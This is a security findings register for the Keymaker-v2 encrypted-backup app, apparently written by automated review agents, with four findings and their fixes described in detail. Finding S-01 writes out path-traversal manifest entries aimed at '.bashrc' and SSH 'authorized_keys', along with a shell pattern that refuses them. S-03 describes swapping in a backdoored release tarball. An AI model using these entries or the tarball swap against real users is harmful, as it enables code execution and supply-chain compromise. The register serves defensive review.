# Security and bug scan, 3 December 2026

A findings register. It records what an automated scan found so the owner can
decide what to fix and in what order. Eight findings, S-01, S-02, S-03, S-04,
S-05, S-06, S-07 and S-08, have since been fixed, and the fixes are merged into
`main`. Every other finding is unfixed.

**Read this first.** Every finding below was produced by automated review agents
and then checked by one or two further agents told to refute it. No human has
reviewed any of it. Treat each entry as a claim with a code location attached,
not as an established fact, until someone has reproduced it.

## 1. Method and limits

- **Baseline.** Branch `claude/brave-wright-rhuth6` at the commit this report
  was added on top of.
- **Finders.** 24 agents, one per subsystem or lens. Section 5 lists what each
  one read and what it did not get to.
- **Verifiers.** 108 agents. Findings claimed at medium or above got two (a code
  trace lens and an exploitability lens). Low and info findings got one.
- **Result.** 90 raw findings, merged here into 73 distinct ones.

Limits that affect how far to trust the result.

1. **No finding was refuted.** All 90 came back "confirmed". Verifiers lowered
   the severity of many, but a zero refutation rate from verifiers that share
   the finders' blind spots is a reason for caution, not comfort.
2. **Most findings rest on code reading.** 31 of 73 were demonstrated by
   running something. The register marks which. Several agents reported that
   `node_modules` and the Python `argon2` package were absent, so they could
   not run the TypeScript or `keym2.py`.
3. **The test suites were not run as part of this scan.**
4. **Absence of a finding is not evidence of absence.** No critical issue was
   reported. That means the agents did not find one, not that none exists.
5. **Severity is the agents' judgement.** Where two verifiers disagreed, both
   values are shown, highest first.

## 2. Summary

| Severity (highest verifier rating) | Count |
|---|---|
| Critical | 0 |
| High | 1 |
| Medium | 7 |
| Low | 53 |
| Info | 12 |

| Status against earlier records | Count |
|---|---|
| New, no prior record found | 38 |
| Partly recorded (a neighbouring item exists, this consequence does not) | 17 |
| Recorded before and still open in the code | 18 |

"Earlier records" means `SECURITY-AUDIT.md`, `docs/reports/*.md` and
`docs/ROADMAP.md`.

| Fix status | Count |
|---|---|
| Fixed and merged into `main` (S-01, S-02, S-03, S-04, S-05, S-06, S-07, S-08) | 8 |
| Not fixed | 65 |
| Total | 73 |

The counts above describe the scan result and have not been changed. S-01 is
fixed by pull request [#331](https://github.com/404SecNotFound/Keymaker-v2/pull/331), S-02 by pull request [#332](https://github.com/404SecNotFound/Keymaker-v2/pull/332), S-03 by pull request [#334](https://github.com/404SecNotFound/Keymaker-v2/pull/334) with a follow-up in pull request [#340](https://github.com/404SecNotFound/Keymaker-v2/pull/340), S-04 by pull request [#345](https://github.com/404SecNotFound/Keymaker-v2/pull/345), S-05 by pull request [#346](https://github.com/404SecNotFound/Keymaker-v2/pull/346), S-06 by pull request [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347) and pull request [#352](https://github.com/404SecNotFound/Keymaker-v2/pull/352), S-07 by pull request [#335](https://github.com/404SecNotFound/Keymaker-v2/pull/335) and S-08 by pull request [#337](https://github.com/404SecNotFound/Keymaker-v2/pull/337), all merged into `main`.

What the scan did not find. No path was reported that lets someone holding only
a container file read the secret, forge a container that authenticates, or
alter the payload undetected. The pre-authentication parser, the chunked AEAD
and the Shamir arithmetic produced no new defects. The findings cluster in four
places.

1. **Release verification.** The recipe and the PQ verifier (S-01, S-03).
2. **UI state that misleads the owner or loses unsaved work.** Key file, pills,
   shares shown for a discarded backup, no unload guard.
3. **Failures reported as "wrong password".** Memory exhaustion and malformed
   input, in both languages.
4. **The Python reference as a tool.** Output handling and messages.


## 3. Register

| ID | Severity | Status | Run | Location | Finding |
|---|---|---|---|---|---|
| [S-01](#s-01) | high / medium | New. Fixed in [#331](https://github.com/404SecNotFound/Keymaker-v2/pull/331), merged | yes | `docs/VERIFYING.md:47` | The documented verification recipe writes server-chosen paths to disk before any signature is checked |
| [S-02](#s-02) | medium | New. Fixed in [#332](https://github.com/404SecNotFound/Keymaker-v2/pull/332), merged | no | `src/components/encryptor/use-encryptor-state.ts:3548` | "Use key file" can be on with no file selected, so the backup is sealed with the password only while the summary says "key file" |
| [S-03](#s-03) | medium | New. Fixed in [#334](https://github.com/404SecNotFound/Keymaker-v2/pull/334) and [#340](https://github.com/404SecNotFound/Keymaker-v2/pull/340), merged | yes | `scripts/verify-pq-signature.mjs:555` | PQ release verifier does not tie the tarball to the Sigstore-signed manifest, so the SLH-DSA key alone can vouch for a swapped tarball |
| [S-04](#s-04) | medium | Partly recorded. Fixed in [#345](https://github.com/404SecNotFound/Keymaker-v2/pull/345), merged | yes | `src/lib/keym-v2.ts:2633` | Printout check reports genuine strips of a password-and-shares backup as belonging to a different backup |
| [S-05](#s-05) | medium / low | Partly recorded. Fixed in [#346](https://github.com/404SecNotFound/Keymaker-v2/pull/346), merged | yes | `src/components/encryptor/use-encryptor-state.ts:1750` | Switching Text to Seed phrase rewrites the typed secret irreversibly and the rewritten text is what gets sealed |
| [S-06](#s-06) | medium / low | Recorded before. Fixed in [#347](https://github.com/404SecNotFound/Keymaker-v2/pull/347) and [#352](https://github.com/404SecNotFound/Keymaker-v2/pull/352), merged | no | `src/components/encryptor/use-encryptor-state.ts:1719` | Clicking an input pill, including the one already selected, destroys an unsaved Text-mode backup or cancels a running job |
| [S-07](#s-07) | medium / low | Recorded before. Fixed in [#335](https://github.com/404SecNotFound/Keymaker-v2/pull/335), merged | yes | `reference/keym2.py:6610` | keym2.py with --out equal to --in can truncate the only container or replace it with plaintext |
| [S-08](#s-08) | medium / low | Recorded before. Fixed in [#337](https://github.com/404SecNotFound/Keymaker-v2/pull/337), merged | yes | `src/lib/keym-v2.ts:1473` | Argon2id memory-allocation failure is reported as a wrong password in the app, keym2.py and the v1 path |
| [S-09](#s-09) | low | New | yes | `public/sw.js:265` | Service worker does not fall back to the cached app when the host answers with an HTTP error |
| [S-10](#s-10) | low | New | no | `src/lib/backup-workflow.ts:354` | Backup checklist marks the recovery test done after a passkey-only verify, leaving the password untested |
| [S-11](#s-11) | low | New | no | `src/components/encryptor/secret-form.tsx:1279` | Editing "Shares to print" silently lowers the threshold to 2 |
| [S-12](#s-12) | low | New | no | `src/components/encryptor/use-encryptor-state.ts:2675` | Wipe during the commit of a streamed encrypt leaves a saved file whose recovery shares were never shown |
| [S-13](#s-13) | low | New | yes | `reference/keym2.py:7200` | keym2.py add-passkey without --salt writes a slot no authenticator can open and reports success |
| [S-14](#s-14) | low | New | no | `src/components/encryptor/shared.ts:721` | File mode treats a text file of bare base64 as a raw legacy container and reports a wrong password |
| [S-15](#s-15) | low | New | no | `src/components/encryptor/use-encryptor-state.ts:1117` | Paper-part text over 64 KiB is refused before the reassembler runs, so large paper backups cannot be pasted or scanned back |
| [S-16](#s-16) | low | New | yes | `src/components/encryptor/use-encryptor-state.ts:1836` | Any non-Keymaker QR code in a scan is fed into the container box and fails or mislabels the whole scan |
| [S-17](#s-17) | low | New | no | `src/components/encryptor/use-encryptor-state.ts:1856` | A second QR scan replaces the paper parts already in the Decrypt box instead of adding to them |
| [S-18](#s-18) | low | New | yes | `src/lib/qr-decode.ts:362` | QR decode drops a second code in the same photo when the first covers 25% or more of the picture |
| [S-19](#s-19) | low | New | no | `src/components/encryptor/use-encryptor-state.ts:1222` | A corrupt single-part paper backup gets a "part 1 of 1" message that hides the real diagnosis |
| [S-20](#s-20) | low | New | no | `src/components/paper-vault.tsx:369` | Printed sheet says to rehearse "with the strips, not the password" even when the strips need the password |
| [S-21](#s-21) | low | New | no | `src/app/globals.css:801` | Backup symbol on self-contained strips prints at 30 mm, a module size the format document rejects as too fine |
| [S-22](#s-22) | low | New | no | `src/components/audio-stego-tool.tsx:248` | Audio carrier picker has no stale guard, so a slow earlier decode overwrites the carrier under the later file's name |
| [S-23](#s-23) | low | New | no | `src/components/audio-stego-tool.tsx:93` | Audio reveal reports a lossless non-WAV copy of a carrier as holding nothing |
| [S-24](#s-24) | low | New | no | `src/components/audio-stego-tool.tsx:293` | Audio pack path leaves the plaintext secret buffer un-erased and a chosen secret file does not arm the inactivity lock |
| [S-25](#s-25) | low | New | no | `src/components/encryptor/use-encryptor-state.ts:1505` | Dice roll log is not covered by the idle lock or Wipe now when the main form is empty |
| [S-26](#s-26) | low | New | no | `src/components/seed-grid.tsx:251` | Seed grid silently discards words beyond 24 on paste and then reports a matching checksum |
| [S-27](#s-27) | low | New | yes | `src/lib/password-policy.ts:107` | Password blocklist misses separator and length variants of its own numeric entries |
| [S-28](#s-28) | low | New | yes | `src/lib/seal-verdict.ts:51` | Sealed verdict and its build gate ignore fetch directives that override default-src |
| [S-29](#s-29) | low | New | no | `src/components/container-inspector.tsx:270` | Decrypt-side inspector labels a key-file slot as plain "Passphrase" |
| [S-30](#s-30) | low | New | yes | `public/sw.js:266` | Offline, any uncached in-scope link returns the home page with status 200 |
| [S-31](#s-31) | low | New | no | `docs/PQ-SIGNING-RUNBOOK.md:132` | PQ signing runbook trial 2.2 cannot pass as written |
| [S-32](#s-32) | low | New | yes | `reference/keym2.py:7068` | keym2.py split turns any file into paper-backup parts without checking it is a container |
| [S-33](#s-33) | low | New | yes | `reference/keym2.py:6601` | decrypt --out narrows an existing file to 0600 but a reader that already has it open still sees the plaintext |
| [S-34](#s-34) | low | New | no | `docs/RECOVERY.md:207` | RECOVERY.md tells the heir to put recovery shares in a plain text file without restricting its permissions |
| [S-35](#s-35) | low | New | yes | `src/lib/keym-v2.ts:858` | Password NFC normalisation depends on the runtime's Unicode version, so app and reference can derive different keys |
| [S-36](#s-36) | low | Partly recorded | yes | `src/lib/keym-v2.ts:732` | v3/v4 slot_table_mac has no freshness, so an earlier authentic slot table can be restored and a later-enrolled slot stripped |
| [S-37](#s-37) | low | Partly recorded | no | `src/components/encryptor/use-encryptor-state.ts:2760` | One-time recovery shares can be shown for a backup that is then discarded when Stop or a pill click lands in the await after share issuance |
| [S-38](#s-38) | low / info | Partly recorded | no | `src/components/encryptor/use-encryptor-state.ts:2944` | Opening with a passkey tries only the first passkey slot, so a prepended dummy slot disables the passkey path |
| [S-39](#s-39) | low | Partly recorded | yes | `src/lib/keym-v2-shamir.ts:511` | One forged low-index strip built from public data makes a set holding enough genuine strips fail with a generic error |
| [S-40](#s-40) | low | Partly recorded | no | `src/lib/keym-v2.ts:2790` | Out-of-memory while opening a payload is reported as a possibly wrong password and the opened stream is not discarded |
| [S-41](#s-41) | low | Partly recorded | no | `src/lib/keymaker-crypto.ts:1499` | Legacy IttyBitz structural failures are untyped and reported as a possible wrong password |
| [S-42](#s-42) | low | Partly recorded | no | `src/lib/keym-v2-selfextract.ts:555` | Self-extracting page keeps recovered plaintext and key material with none of the app's post-decrypt protections |
| [S-43](#s-43) | low | Partly recorded | no | `src/lib/audio-stego.ts:310` | Audio decoded-sample cap applies only after decodeAudioData has allocated the full buffer |
| [S-44](#s-44) | low | Partly recorded | no | `src/components/sealed-status.tsx:110` | "Check now" verifies the service-worker cache, not the document the tab is running |
| [S-45](#s-45) | low | Partly recorded | no | `public/sw.js:198` | Two Keymaker deployments on one origin delete each other's offline cache |
| [S-46](#s-46) | low | Partly recorded | no | `public/sw.js:204` | A tab holding unsaved work after another tab accepts an update loses chunks it has not loaded and can run a mixed build |
| [S-47](#s-47) | low | Partly recorded | yes | `reference/keym2.py:6633` | keym2.py command-line secret warnings are wrong in both directions |
| [S-48](#s-48) | low | Recorded before, still open | no | `scripts/verify-manifest.mjs:123` | Signed manifests carry no version or freshness, so any older signed deployment verifies forever |
| [S-49](#s-49) | low | Recorded before, still open | no | `src/components/encryptor/use-encryptor-state.ts:4032` | No unload guard, so reload, tab close, a same-tab link or a missed file drop discards one-time shares or an unsaved backup |
| [S-50](#s-50) | low | Recorded before, still open | no | `src/components/encryptor/use-encryptor-state.ts:2766` | A File-mode backup exists only in one auto-triggered download with no way to download it again |
| [S-51](#s-51) | low | Recorded before, still open | yes | `src/components/encryptor/use-encryptor-state.ts:2851` | A pasted KEYM1 or legacy blob that fails to base64-decode is reported as a wrong password |
| [S-52](#s-52) | low | Recorded before, still open | yes | `reference/keym.py:447` | keym.py refuses KEYM1 text that the web app opens (UTF-8 BOM, stripped base64 padding, UTF-16) |
| [S-53](#s-53) | low | Recorded before, still open | no | `src/components/encryptor/use-encryptor-state.ts:1209` | A stale paper-part reassembly can overwrite newer text in the Decrypt box |
| [S-54](#s-54) | low / info | Recorded before, still open | no | `src/lib/keym-v2-selfextract.ts:436` | Self-extracting page commits to the first slot that unwraps, so a spliced v2 slot makes a valid page unopenable |
| [S-55](#s-55) | low | Recorded before, still open | no | `src/components/encryptor/use-encryptor-state.ts:2589` | Passkey enrolment leaves an orphaned passkey with no message when the encrypt is stopped or fails |
| [S-56](#s-56) | low | Recorded before, still open | yes | `src/lib/kdf-calibration.ts:195` | A contention-inflated KDF calibration lowers Argon2id memory below the 64 MiB default without confirmation |
| [S-57](#s-57) | low | Recorded before, still open | yes | `reference/keym2.py:6789` | keym2.py decrypt answers a parts file, share, v1 container or KEYM1 text with "decryption failed" |
| [S-58](#s-58) | low | Recorded before, still open | yes | `reference/keym2.py:6685` | keym2.py password prompt and encoding failures end in the "internal error" message |
| [S-59](#s-59) | low | Recorded before, still open | yes | `reference/keym2.py:195` | keym2.py and keym.py cannot run at all without argon2-cffi, even for commands that need no Argon2id |
| [S-60](#s-60) | low | Recorded before, still open | no | `src/lib/keymaker-crypto.ts:743` | App refuses on decrypt passwords the reference accepts (over 1,024 UTF-16 units or containing NUL) |
| [S-61](#s-61) | low | Recorded before, still open | no | `docs/HOW-IT-WORKS.md:127` | HOW-IT-WORKS.md presents the frozen v1 construction as the current pipeline |
| [S-62](#s-62) | info | New | no | `src/lib/keym-v2-selfextract.ts:108` | webcryptoProfileViolations reports no violations for containers the page rejects |
| [S-63](#s-63) | info | New | no | `src/lib/audio-stego.ts:271` | Carrier header fields are copied unvalidated into the written WAV |
| [S-64](#s-64) | info | New | yes | `src/components/encryptor/use-encryptor-state.ts:3235` | Text-mode decrypt drops a leading UTF-8 BOM from the authenticated plaintext |
| [S-65](#s-65) | info | New | yes | `src/components/container-inspector.tsx:356` | Inspector header peek fails for some armor line-wrap widths |
| [S-66](#s-66) | info | New | yes | `src/components/container-inspector.tsx:243` | Inspector itemises headers the readers reject, with the authenticated-table marker |
| [S-67](#s-67) | info | New | yes | `src/lib/keym-v2.ts:858` | Lone surrogates in a password are handled differently by the app and the reference |
| [S-68](#s-68) | info | New | yes | `reference/keym2.py:2416` | Reference aborts the slot walk on a wrong-length PRF output where the app skips the slot |
| [S-69](#s-69) | info | New | no | `README.md:746` | README says the built out/ can be opened from disk, contradicting its own file:// warning |
| [S-70](#s-70) | info | Partly recorded | yes | `reference/keym2.py:2938` | rewrap_slot slot-type guard is skipped for a slot this build cannot parse |
| [S-71](#s-71) | info | Partly recorded | no | `src/app/layout.tsx:105` | On a shared github.io origin, CSP 'self' and the SKIP_WAITING scope check do not separate Keymaker from sibling project sites |
| [S-72](#s-72) | info | Partly recorded | no | `src/lib/keym-v2.ts:1444` | No key commitment in the slot wrap or payload AEADs, and the design documents do not discuss it |
| [S-73](#s-73) | info | Recorded before, still open | no | `src/lib/webauthn-prf.ts:182` | Passkey relying party is the whole hosting origin |

## 4. Details

### S-01

**The documented verification recipe writes server-chosen paths to disk before any signature is checked**

- Kind. vulnerability
- Severity. high / medium
- Status. New. Fixed in pull request [#331](https://github.com/404SecNotFound/Keymaker-v2/pull/331), merged into `main`.
- Location. `docs/VERIFYING.md:47`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

The mirror recipe in docs/VERIFYING.md (lines 41-53) downloads SHA256SUMS from the site under examination, strips the hash column with sed, and passes each remaining string straight to `curl -fsSL --create-dirs -o "$path" "$BASE/$path"`. The path is never validated, and the manifest's signature is only checked afterwards (the cosign step at lines 72-78). The whole point of the recipe is the case where the serving origin is not trusted, and in that case the origin controls SHA256SUMS completely. An entry such as `<hash>  ../../.bashrc` or `<hash>  /home/alice/.ssh/authorized_keys` makes curl create directories and overwrite that file with content the origin serves. curl collapses `../` in the URL, so the content is fetched from the same host's root, which the same attacker serves. Because the attacker also chooses the hashes, the following `sha256sum -c SHA256SUMS` prints OK for each planted file and exits 0, so nothing looks wrong until the cosign step, by which time the write has happened. A line that does not match the sed pattern passes through unchanged and is used as a path too. The same block is shipped inside the app: scripts/verifying-doc.cjs line 70 extracts the whole block as `sums`, next.config.js line 114 compiles it into KEYMAKER_VERIFY_SHA256SUM, and src/app/verify/page.tsx line 66 prints it on the Verify page. scripts/verify-recipe-test.mjs executes the block only against an honest out/ and never hands it a hostile manifest.

**How it plays out**

An attacker who controls what the Pages origin serves (compromised hosting account, CDN or TLS path - the exact threat VERIFYING.md is written for) serves a SHA256SUMS containing `../../.bashrc`, `../../.ssh/authorized_keys` or an absolute path, plus matching content. A careful user follows the documented recipe to check the deployment. Before any signature check runs, their shell startup file or SSH keys are overwritten with attacker content, which gives code execution on the machine the user then uses to handle seed phrases. `sha256sum -c` reports OK throughout.

**Suggested fix**

Reorder the recipe so the manifest's signature is verified (cosign verify-blob, or verify-manifest's signature half) immediately after fetching SHA256SUMS and SHA256SUMS.sigstore, and before any path from it is used. Independently, refuse unsafe paths inside the loop, for example `case "$path" in /*|*..*|-*|'') echo "refusing $path" >&2; exit 1;; esac`, and reject any line that does not match the `<64 hex>  <path>` shape instead of letting sed pass it through. Add a hostile-manifest negative control to scripts/verify-recipe-test.mjs (an entry with `../` and one absolute path must be refused and nothing written outside site/). The in-app verify page picks the fix up automatically since it is generated from the same block.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

**Resolution**

Fixed in pull request [#331](https://github.com/404SecNotFound/Keymaker-v2/pull/331) (branch `claude/s-01-verify-recipe-paths`, head commit `81c7636`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. The finding was reproduced on unmodified `main` against a local hostile server before fixing. A manifest with a `../../` entry, an absolute path and an unhashed line wrote three files outside `site/`, and the recipe exited 0. The recipe in `docs/VERIFYING.md` now fetches the manifest and bundle, checks the signature, and only then fetches files. Before any fetch the whole manifest must be `<64 hex>  <plain relative path>` lines, entries naming the manifest or its signature are refused, and a NUL byte is refused. The checks and the loop read one snapshot of the manifest, and the fetch branch is reached only when every check reports clean. The loop variable was renamed from `path` to `file`. The step after the recipe now says to run `npm ci` and `verify-manifest.mjs` in the clone and never inside the mirrored folder. The `/verify` page follows the same order. `scripts/verify-recipe-test.mjs` gained 37 hostile or refusal cases, each shown to fail with the relevant part of the fix removed. `scripts/verify-manifest.mjs` was read and left unchanged, because it never uses a manifest path for file I/O. Not verified: macOS, zsh and BSD tools (reasoned only), `cosign verify-blob` itself (cosign is not installed), and Windows (emulated with a curl wrapper).

### S-02

**"Use key file" can be on with no file selected, so the backup is sealed with the password only while the summary says "key file"**

- Kind. bug
- Severity. medium
- Status. New. Fixed in pull request [#332](https://github.com/404SecNotFound/Keymaker-v2/pull/332), merged into `main`.
- Location. `src/components/encryptor/use-encryptor-state.ts:3548`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

The Encrypt button gate (isProcessButtonDisabled, use-encryptor-state.ts:3548-3575) never looks at useKeyFile/keyFile, and processData reads the key file as `keyFileBuffer = keyFile ? await keyFile.arrayBuffer() : null` (line 2512). So with the "Use key file" switch on and nothing selected, the container is written with no key file. The route into that state is the recommended one: the key-file panel offers "Generate & download new key file" (secret-form.tsx:181-188), whose handler generateKeyFile (use-encryptor-state.ts:2172-2178) only downloads 64 random bytes and toasts "Your new key file has been downloaded" - it never calls setKeyFile. The tooltip says "Use the generator to create a new, highly secure key file (recommended)... This file will be required along with your password to decrypt data." The Advanced panel's "Effective configuration" line is driven by the switch alone (`{useKeyFile && " · key file"}`, secret-form.tsx:1353), so it states a key file is in effect when none is. Only the access-rule line and receipt (derived from `useKeyFile && keyFile !== null`, line 2248) say plain "Passphrase", which does not read as a warning. On the way back in, the reader mixes in whatever key file is supplied regardless of the slot's key-file flag (keym-v2.ts:1343 -> buildKdfInput:857-865), so supplying the generated key file to a container sealed without one produces a different KDF input and the generic failure.

**How it plays out**

Owner opens Advanced, turns on "Use key file", clicks "Generate & download new key file", sees the toast and "Effective configuration: ... · key file", types a password and encrypts. Result 1 (security): the backup opens with the password alone; the second factor the owner believes in, and stores separately, protects nothing. Result 2 (recovery): later the owner or an heir turns on "Use key file" on Decrypt, selects keymaker-key.bin and the right password, and gets "Decryption failed. The password or key file may be incorrect, or the data may be corrupted" - every attempt fails until someone thinks to try without the key file they were told is required.

**Suggested fix**

Make generateKeyFile also select what it generated (setKeyFile(new File([keyData], 'keymaker-key.bin')) and setUseKeyFile(true)), and treat `useKeyFile && !keyFile` as an incomplete form on Encrypt: disable the button with a sentence saying a key file is switched on but none is chosen. Drive the "Effective configuration" line from the same policy value the receipt uses. Optionally, on Decrypt, when the header's slot flag says no key file is used and one was supplied, say so before deriving.

**Prior record**

None found in SECURITY-AUDIT.md, docs/reports or docs/ROADMAP.md.

**Resolution**

Fixed in pull request [#332](https://github.com/404SecNotFound/Keymaker-v2/pull/332) (branch `claude/s-02-keyfile-gate`, head commit `bf50f99`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. The scan marked this finding as code reading only. It was later reproduced in Chromium on unmodified `main`, driving the real UI. Encrypt was enabled with the switch on and no file, the summary said key file, the backup opened with the password alone, and the password plus the generated key file failed to open it. The fix has these parts. On Encrypt the generator selects the file it downloads and leaves the switch on. Encrypt is blocked while the switch is on and no key file is chosen, with a sentence saying why, and `processData` refuses the same state. The Effective configuration line reads the access policy. On Decrypt the generator only downloads. A generated key file can be downloaded again while it is selected. The new spec `tests/browser/keyfile-gate.spec.ts` has 12 tests, and each fix part was shown to fail a test when removed. Known limits that remain open: a lost download can still cost a backup, because the generated file is selected whether or not the browser saved it; removing the key file while encryption is running leaves the summary disagreeing with the receipt (the receipt is correct); and the optional Decrypt-side hint from the suggested fix is not implemented.

### S-03

**PQ release verifier does not tie the tarball to the Sigstore-signed manifest, so the SLH-DSA key alone can vouch for a swapped tarball**

- Kind. vulnerability
- Severity. medium
- Status. New. Fixed in pull request [#334](https://github.com/404SecNotFound/Keymaker-v2/pull/334) and pull request [#340](https://github.com/404SecNotFound/Keymaker-v2/pull/340), merged into `main`.
- Location. `scripts/verify-pq-signature.mjs:555`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

verifyRelease checks the manifest and the tarball independently. Step 7 (lines 544-551) compares SHA-256 of the given SHA256SUMS with the statement. Step 8 (lines 555-558) compares SHA-256 of the given tarball with the statement. Step 9 (line 586) hands only `manifest` to the Sigstore verifier. Nothing checks that the tarball's contents match the Sigstore-verified SHA256SUMS, or that the SHA256SUMS packed inside the tarball (release.yml packs `out/`, manifest included) equals the standalone one. So the tarball is bound to the release by the SLH-DSA statement alone, while the Sigstore half vouches only for a manifest file the user never runs. Design section 10.1 item 5 (rated High there) and section 11.4 step 9 exist to stop one stolen long-lived key from being enough; for the tarball, which is the thing the success line says a pass covers, it is enough. The feature is not live yet (no key exists), which is why this is medium and not high.

**How it plays out**

An attacker who has stolen the offline SLH-DSA key, but has not compromised CI or Sigstore, takes the genuine SHA256SUMS and SHA256SUMS.sigstore of a real release. They build a backdoored keymaker-vX.Y.Z.tar.gz, write a statement with the genuine sha256sums-sha256 and the backdoored tarball's hash, and sign it. They serve those five assets (mirror, compromised GitHub account, or edited mutable release). The user runs the documented full verifier with --sigstore-bundle and the correct fingerprint. All nine steps pass and the output says the pass covers the release tarball. The user then unpacks and runs the backdoored build; `sha256sum -c SHA256SUMS` inside the unpacked folder also passes because it uses the attacker's embedded manifest.

**Suggested fix**

Make the tarball depend on the Sigstore half as well. Either (a) have the verifier read the tarball, require its embedded SHA256SUMS to be byte-identical to the given one, and check every member against it with no unlisted files; or (b) have release.yml Sigstore-sign the tarball (or a file carrying its hash) and add that bundle as a required step. Update section 11.4 first, then add a negative control: a validly SLH-DSA-signed statement with a genuine manifest and a swapped tarball must fail.

**Prior record**

Not recorded. docs/PQ-RELEASE-SIGNATURE.md 10.1 item 5 and 11.4 step 9 state the rule but not this gap; PQC-AUDIT-2026-12-03 P0-5 does not mention it.

**Resolution**

Fixed in pull request [#334](https://github.com/404SecNotFound/Keymaker-v2/pull/334) (branch `claude/s-03-pq-tarball-binding`, head commit `22d382a`), with a follow-up in pull request [#340](https://github.com/404SecNotFound/Keymaker-v2/pull/340) (branch `claude/s-03-prune-empty-dirs`, head commit `e3c180b`). Both are merged into `main`, and all 15 CI checks passed on each head commit before merging. The verifier now reads the tarball and binds it to the Sigstore-verified manifest. A new strict gzip and tar reader, `scripts/release-tarball.mjs`, runs at step 8 of `scripts/verify-pq-signature.mjs`. The `SHA256SUMS` packed inside the tarball must be byte-identical to the given one. Every regular file must be listed in that manifest with the same SHA-256, and every listed file must be present. Only `SHA256SUMS.sigstore` and an empty `.nojekyll` may be packed without being listed. Unlisted directories, names that collide once case and Unicode form are ignored, Windows device names, a non-zero uid, gid or mtime, and group or other write bits are refused. The reader also refuses more than 20,000 members or more than 1 MiB of names, as each member is read. `docs/PQ-RELEASE-SIGNATURE.md` section 11.4 was written first and gained the binding rules and the limits. A new frozen fixture, v9.9.7, sits under `scripts/fixtures/pq/` and no existing fixture file or line changed. The Package step in `release.yml` gained `--mode=go-w --format=gnu`, so the tarball modes no longer depend on the runner's umask. Pull request [#340](https://github.com/404SecNotFound/Keymaker-v2/pull/340) made two further changes to `release.yml`. The Package step now deletes empty directories from its copy of `out/` before packing, because the reader refuses an empty directory and `next build` leaves one under `out/_next/`. A new step runs the same reader on the packed tarball, so a tarball the verifier would refuse fails the workflow. The pull request reports that three independent reviews tried to defeat the binding with hostile archives across GNU tar, bsdtar, busybox tar and Python tarfile and found no bypass. Each rule of the reader was removed in turn and at least one test failed for each, and removing the step 8 hash comparison fails four checks. `npm run test:pq-signature` passed with 772 checks. Not verified. The `release.yml` changes have not run on a GitHub runner, because they run only on a tag. Byte identity of the tarball was checked with local GNU tar 1.35 and gzip 1.12 only. Why the empty directory has not reached the tarballs of earlier releases is not established, and deleting empty directories makes the tarball independent of the answer. Execute bits and group or other read bits are not bound, as section 11.4 states.

### S-04

**Printout check reports genuine strips of a password-and-shares backup as belonging to a different backup**

- Kind. bug
- Severity. medium
- Status. Partly recorded. Fixed in pull request [#345](https://github.com/404SecNotFound/Keymaker-v2/pull/345), merged into `main`.
- Location. `src/lib/keym-v2.ts:2633`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

shamirSlotSaltsKeym2() collects slot salts only for slot type 0x02 (`slot.slotType === KEYM2_SLOT_TYPE_SHAMIR`). A backup written with "The strips need the password too" (encryptKeym2WithSharesRequired, §4.8) has a single 0x03 slot, whose strips are ordinary KMSHARE2 records with set id share_set_id_v2(slot_salt), FORMAT-V2-DESIGN.md §4.8 says such a strip "carries a set code (§4.6) like any other". The helper returns an empty list for that container. Two callers depend on it: (1) printout-check.ts backupSetIds() (line 84) gets an empty id list, so checkPrintoutCode() sets belongs = "no" for every genuine strip, printoutFindingIsProblem() flags it as a problem, and describePrintoutFinding() says the strip "reads correctly, but it is from a different backup. Keep it with the backup it belongs to."; (2) containerSetCodes() in src/components/encryptor/shared.ts:915-917 returns [], so the owner's paper-vault sheet prints no set code for the strips to be matched against. The sibling helper sharesNeedPasswordKeym2() and reference/keym2.py's inspect (set code printed for 0x03) both handle 0x03 correctly, so this is an omission in one helper, not a design decision.

**How it plays out**

Owner creates a backup with recovery shares and "The strips need the password too" (2-of-3), prints the paper vault, then uses "Check this printout" on the Recovery tab as the workflow asks. Every correct strip is reported as a problem belonging to a different backup. In this mode the strips are mandatory, fewer than k strips loses the backup permanently even with the password, so an owner who believes the tool and discards, re-files or reprints 'wrong' strips (they cannot be reissued) is steered toward permanent loss; at minimum the printout-check step can never complete for this backup type. The message also says "any 2 open it" for a set that needs the password as well.

**Suggested fix**

Have shamirSlotSaltsKeym2 include KEYM2_SLOT_TYPE_BOTH slots (or add a share-set-salts helper that does and use it in printout-check.ts and containerSetCodes). Carry whether the matching slot is 0x03 into the finding so the sentence says "any k, with the password". Add a 0x03 container to scripts/printout-check-test.mjs with a negative control.

**Prior record**

Not recorded as such. docs/ROADMAP.md:984 (item 9.1) covers a sibling defect, the inheritance plan ignoring "The strips need the password too", but not the printout check or the missing set code on the paper-vault sheet.

**Resolution**

Fixed in pull request [#345](https://github.com/404SecNotFound/Keymaker-v2/pull/345) (branch `claude/s-04-printout-check-shares`, head commit `7cbfe12`). The pull request is merged into `main`, and all 15 CI checks passed on its head commit before merging. The head commit is a merge of `main` into the branch that resolved a conflict in `CHANGELOG.md`, and an earlier merge did the same. The container format is unchanged. A new function, `shareSlotsKeym2` in `src/lib/keym-v2.ts`, returns every slot that carries a share set, the Shamir slot (0x02) and the password-and-shares slot (0x03), with a flag for whether the strips also need the password. `shamirSlotSaltsKeym2` now returns the salts of both slot types, so the paper vault sheet prints a set code for a password-and-shares backup. `src/lib/printout-check.ts` matches a strip in full against either slot type. A strip that matches a 0x03 slot is described as opened by any k of them with the password. A strip that matches no slot, because it is from another backup or no backup is on screen, says nothing definite about the password and reads that any k open it, with the password if the backup was made that way. The second commit made that change, because a flag that read false for an unmatched strip would have told its holder that the strips alone suffice. The new cases in `scripts/printout-check-test.mjs` and `tests/browser/printout-check.spec.ts` accept password-and-shares strips against their own backup, refuse them against another password-and-shares backup, a shares-only backup, a password-only backup and a four-byte near match, refuse strips that differ in one set id byte, and match each set to its own slot in a backup that holds both slot types. Not verified. The pull request reports that typecheck, release-notes, recovery, a plain build and the Chromium browser run passed locally before `main` moved, and says CI covers the current base. No source says the new tests were shown to fail with the fix removed. Beyond the scan's own run, no source says the finding was reproduced on unmodified `main` before the fix.
